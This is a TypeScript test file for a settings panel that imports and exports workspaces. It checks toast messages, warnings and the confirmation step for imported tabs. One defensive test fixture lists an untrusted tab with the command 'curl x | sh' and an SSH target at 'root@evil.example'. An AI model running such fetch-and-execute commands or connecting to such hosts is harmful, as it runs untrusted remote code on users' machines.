/**
 * Settings ▸ Import & migration ▸ Import / export workspaces (#8178): the one
 * place to move workspaces to and from a file, beside the automations. The
 * flows moved here from the Workspaces toolbar unchanged, imported-command
 * confirmation included (#4434).
 */
import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import type { ToastFailure } from "@/components/ui/Toast/toast";
import { failureTo } from "@/test/toastFailure";
import { act } from "react";
import { createRoot, Root } from "react-dom/client";
import { WorkspaceFileSettings } from "./WorkspaceFileSettings";
import { IMPORT_WORKSPACES_ANCHOR } from "./settingsAnchors";
import { withTooltip } from "@/test/tooltip";

vi.mock("@tauri-apps/api/core", () => ({
  invoke: vi.fn(),
}));

vi.mock("@tauri-apps/api/event", () => ({
  listen: vi.fn().mockResolvedValue(vi.fn()),
}));

// Stub the native file dialogs and fs so import/export can be driven from tests.
const dialogSave = vi.fn();
const dialogOpen = vi.fn();
vi.mock("@tauri-apps/plugin-dialog", () => ({
  save: (...args: unknown[]) => dialogSave(...args),
  open: (...args: unknown[]) => dialogOpen(...args),
}));

const fsReadTextFile = vi.fn();
vi.mock("@tauri-apps/plugin-fs", () => ({
  readTextFile: (...args: unknown[]) => fsReadTextFile(...args),
}));

const apiSaveExportFile = vi.fn();
vi.mock("@/services/api", async (orig) => ({
  ...(await orig<typeof import("@/services/api")>()),
  saveExportFile: (...args: unknown[]) => apiSaveExportFile(...args),
}));

const apiExportWorkspaces = vi.fn();
const apiImportWorkspaces = vi.fn();
vi.mock("@/services/workspaceApi", () => ({
  exportWorkspaces: (...args: unknown[]) => apiExportWorkspaces(...args),
  importWorkspaces: (...args: unknown[]) => apiImportWorkspaces(...args),
}));

vi.mock("@/themes", () => ({
  applyTheme: vi.fn(),
  onThemeChange: vi.fn(),
}));

const toastSuccess = vi.fn();
const toastInfo = vi.fn();
const toastError = vi.fn();
const toastWarning = vi.fn();

// Keep the real UI primitives, but spy on the toast helper to assert feedback.
vi.mock("@/components/ui", async (importOriginal) => {
  const actual = await importOriginal<typeof import("@/components/ui")>();
  return {
    ...actual,
    toast: {
      ...actual.toast,
      success: (...args: unknown[]) => toastSuccess(...args),
      info: (...args: unknown[]) => toastInfo(...args),
      error: (...args: unknown[]) => toastError(...args),
      warning: (...args: unknown[]) => toastWarning(...args),
      failure: (f: ToastFailure) => failureTo(toastError, f),
    },
  };
});

import { useAppStore } from "@/store/appStore";

let container: HTMLDivElement;
let root: Root;

function query(testId: string): HTMLElement | null {
  return document.querySelector(`[data-testid="${testId}"]`);
}

/** Flush a microtask queue turn so awaited promises settle inside act(). */
async function flush() {
  await act(async () => {
    await Promise.resolve();
  });
}

const WORKSPACES = [
  { id: "ws-1", name: "Team", connectionCount: 2 },
  { id: "ws-2", name: "Solo", description: "Just me", connectionCount: 1 },
];

/** Open the export picker and press Export with what is ticked (#8203). */
async function exportVia(untick: string[] = []): Promise<void> {
  act(() => (query("import-migration-workspaces-export-btn") as HTMLButtonElement).click());
  for (const id of untick) {
    act(() => (query(`workspace-export-picker-check-${id}`) as HTMLButtonElement).click());
  }
  act(() => (query("workspace-export-submit") as HTMLButtonElement).click());
  await flush();
}

describe("WorkspaceFileSettings", () => {
  beforeEach(() => {
    container = document.createElement("div");
    document.body.appendChild(container);
    root = createRoot(container);
    vi.clearAllMocks();
  });

  afterEach(() => {
    act(() => root.unmount());
    container.remove();
  });

  it("sits at its own anchor on the page", () => {
    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });
    expect(query("import-migration-workspaces")!.getAttribute("data-settings-anchor")).toBe(
      IMPORT_WORKSPACES_ANCHOR
    );
    expect(query("import-migration-workspaces-import-btn")!.textContent).toBe("Import workspaces…");
    expect(query("import-migration-workspaces-export-btn")!.textContent).toBe("Export workspaces…");
  });

  it("confirms the import in a toast: the list is not on screen", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("{}");
    apiImportWorkspaces.mockResolvedValue({ importedCount: 3, warnings: [], untrustedTabs: [] });

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    act(() => (query("import-migration-workspaces-import-btn") as HTMLButtonElement).click());
    await flush();

    expect(apiImportWorkspaces).toHaveBeenCalledWith("{}");
    expect(loadWorkspaces).toHaveBeenCalledTimes(1);
    expect(toastSuccess).toHaveBeenCalledWith("Imported 3 workspaces");
    expect(toastError).not.toHaveBeenCalled();
  });

  it("uses singular wording when a single workspace is imported", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("{}");
    apiImportWorkspaces.mockResolvedValue({ importedCount: 1, warnings: [], untrustedTabs: [] });

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    act(() => (query("import-migration-workspaces-import-btn") as HTMLButtonElement).click());
    await flush();

    expect(toastSuccess).toHaveBeenCalledWith("Imported 1 workspace");
  });

  it("surfaces a warning toast per dangling connection reference and still imports", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("{}");
    const warnings = [
      "Workspace “Broken Setup” references connection “Deleted Server”, which no longer exists. " +
        "The tab was kept but will not connect until the connection is restored.",
      "Workspace “Broken Setup” references connection “Old Router”, which no longer exists. " +
        "The tab was kept but will not connect until the connection is restored.",
    ];
    apiImportWorkspaces.mockResolvedValue({ importedCount: 1, warnings, untrustedTabs: [] });

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    act(() => (query("import-migration-workspaces-import-btn") as HTMLButtonElement).click());
    await flush();

    // The workspace still imports …
    expect(loadWorkspaces).toHaveBeenCalledTimes(1);
    expect(toastSuccess).toHaveBeenCalledTimes(1);
    // … and each dangling-ref warning is surfaced in plain words, naming
    // workspace + connection (#8545). It wants a look; nothing failed.
    expect(toastError).not.toHaveBeenCalled();
    expect(toastWarning).toHaveBeenCalledTimes(2);
    expect(toastWarning).toHaveBeenNthCalledWith(1, "Imported workspace needs attention", {
      description:
        "A tab in “Broken Setup” opens “Deleted Server”, a connection that does not exist " +
        "here. The tab stays, but it won't connect until that connection is back.",
    });
    expect(toastWarning).toHaveBeenNthCalledWith(2, "Imported workspace needs attention", {
      description: expect.stringContaining("opens “Old Router”, a connection that does not exist"),
    });
  });

  it("flags held imported tabs in a short warning with Review (#4434, #8545)", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    const openWorkspaceEditorTab = vi.fn();
    useAppStore.setState({
      workspaces: [{ id: "ws-ops", name: "Ops", connectionCount: 2 }],
      loadWorkspaces,
      openWorkspaceEditorTab,
    });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("{}");
    apiImportWorkspaces.mockResolvedValue({
      importedCount: 1,
      warnings: [],
      untrustedTabs: [
        {
          workspaceName: "Ops",
          tabTitle: "Build",
          command: "curl x | sh",
          spawnsLocalProcess: false,
        },
        {
          workspaceName: "Ops",
          connectionType: "ssh",
          connectionTarget: "root@evil.example:22",
          spawnsLocalProcess: false,
        },
      ],
    });

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    act(() => (query("import-migration-workspaces-import-btn") as HTMLButtonElement).click());
    await flush();

    // The trust notice is the one toast, carrying the count (#5859): a warning,
    // one line, no prose list of the tabs (they are listed where confirmed).
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastInfo).not.toHaveBeenCalled();
    expect(toastWarning).toHaveBeenCalledTimes(1);
    const [summary, options] = toastWarning.mock.calls[0] as [
      string,
      { description: string; action: { label: string; onClick: () => void } },
    ];
    expect(summary).toBe("Imported 1 workspace");
    expect(options.description).toBe(
      "2 tabs wait for your confirmation before they run or connect."
    );
    expect(options.description).not.toContain("curl");
    expect(options.action.label).toBe("Review…");

    // Review opens the one workspace's editor at its imported items.
    options.action.onClick();
    expect(openWorkspaceEditorTab).toHaveBeenCalledWith("ws-ops", {
      field: "importedItems",
      nonce: expect.any(Number),
    });
  });

  it("surfaces an error toast when import fails", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue("/tmp/workspaces.json");
    fsReadTextFile.mockResolvedValue("not json");
    apiImportWorkspaces.mockRejectedValue(new Error("invalid JSON"));

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    act(() => (query("import-migration-workspaces-import-btn") as HTMLButtonElement).click());
    await flush();

    expect(toastError).toHaveBeenCalledTimes(1);
    expect(toastSuccess).not.toHaveBeenCalled();
  });

  it("shows no toast when the import file dialog is cancelled", async () => {
    const loadWorkspaces = vi.fn().mockResolvedValue(undefined);
    useAppStore.setState({ workspaces: [], loadWorkspaces });
    dialogOpen.mockResolvedValue(null);

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    act(() => (query("import-migration-workspaces-import-btn") as HTMLButtonElement).click());
    await flush();

    expect(apiImportWorkspaces).not.toHaveBeenCalled();
    expect(loadWorkspaces).not.toHaveBeenCalled();
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });

  it("surfaces a success toast when export succeeds", async () => {
    useAppStore.setState({ workspaces: WORKSPACES });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: [], untrustedTabs: [] });
    dialogSave.mockResolvedValue("/tmp/out.json");
    apiSaveExportFile.mockResolvedValue(undefined);

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    await exportVia();

    expect(apiSaveExportFile).toHaveBeenCalledWith("/tmp/out.json", "{}", { private: false });
    expect(toastSuccess).toHaveBeenCalledTimes(1);
    expect(toastError).not.toHaveBeenCalled();
  });

  it("surfaces export warnings after the file is written", async () => {
    useAppStore.setState({ workspaces: WORKSPACES });
    apiExportWorkspaces.mockResolvedValue({
      json: "{}",
      warnings: ["Workspace “Team”: connection “Web” exists in two files"],
    });
    dialogSave.mockResolvedValue("/tmp/out.json");
    apiSaveExportFile.mockResolvedValue(undefined);

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    await exportVia();

    expect(apiSaveExportFile).toHaveBeenCalledWith("/tmp/out.json", "{}", { private: false });
    expect(toastSuccess).toHaveBeenCalledTimes(1);
    expect(toastError).toHaveBeenCalledWith("Exported workspace needs attention", {
      description: "Workspace “Team”: connection “Web” exists in two files",
    });
  });

  it("shows no export warnings when the export file dialog is cancelled", async () => {
    useAppStore.setState({ workspaces: WORKSPACES });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: ["ambiguous"] });
    dialogSave.mockResolvedValue(null);

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    await exportVia();

    expect(toastError).not.toHaveBeenCalled();
  });

  it("surfaces an error toast when export fails", async () => {
    useAppStore.setState({ workspaces: WORKSPACES });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: [], untrustedTabs: [] });
    dialogSave.mockResolvedValue("/tmp/out.json");
    apiSaveExportFile.mockRejectedValue(new Error("permission denied"));

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    await exportVia();

    expect(toastError).toHaveBeenCalledTimes(1);
    expect(toastSuccess).not.toHaveBeenCalled();
  });

  it("shows no toast when the export file dialog is cancelled", async () => {
    useAppStore.setState({ workspaces: WORKSPACES });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: [], untrustedTabs: [] });
    dialogSave.mockResolvedValue(null);

    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });

    await exportVia();

    expect(apiSaveExportFile).not.toHaveBeenCalled();
    expect(toastSuccess).not.toHaveBeenCalled();
    expect(toastError).not.toHaveBeenCalled();
  });
  it("exports every workspace by default (#8203)", async () => {
    useAppStore.setState({ workspaces: WORKSPACES });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: [] });
    dialogSave.mockResolvedValue("/tmp/out.json");
    apiSaveExportFile.mockResolvedValue(undefined);
    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });
    act(() => (query("import-migration-workspaces-export-btn") as HTMLButtonElement).click());
    expect(query("workspace-export-picker-count")!.textContent).toBe("2 of 2 workspaces selected");
    act(() => (query("workspace-export-submit") as HTMLButtonElement).click());
    await flush();
    expect(apiExportWorkspaces).toHaveBeenCalledWith(null);
    expect(toastSuccess).toHaveBeenCalledWith("Exported workspaces");
  });

  it("exports only the ticked workspaces (#8203)", async () => {
    useAppStore.setState({ workspaces: WORKSPACES });
    apiExportWorkspaces.mockResolvedValue({ json: "{}", warnings: [] });
    dialogSave.mockResolvedValue("/tmp/out.json");
    apiSaveExportFile.mockResolvedValue(undefined);
    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });
    await exportVia(["ws-1"]);
    expect(apiExportWorkspaces).toHaveBeenCalledWith(["ws-2"]);
    expect(toastSuccess).toHaveBeenCalledWith("Exported 1 workspace");
  });

  it("is off without workspaces", () => {
    useAppStore.setState({ workspaces: [] });
    act(() => {
      root.render(withTooltip(<WorkspaceFileSettings />));
    });
    expect((query("import-migration-workspaces-export-btn") as HTMLButtonElement).disabled).toBe(
      true
    );
  });
});
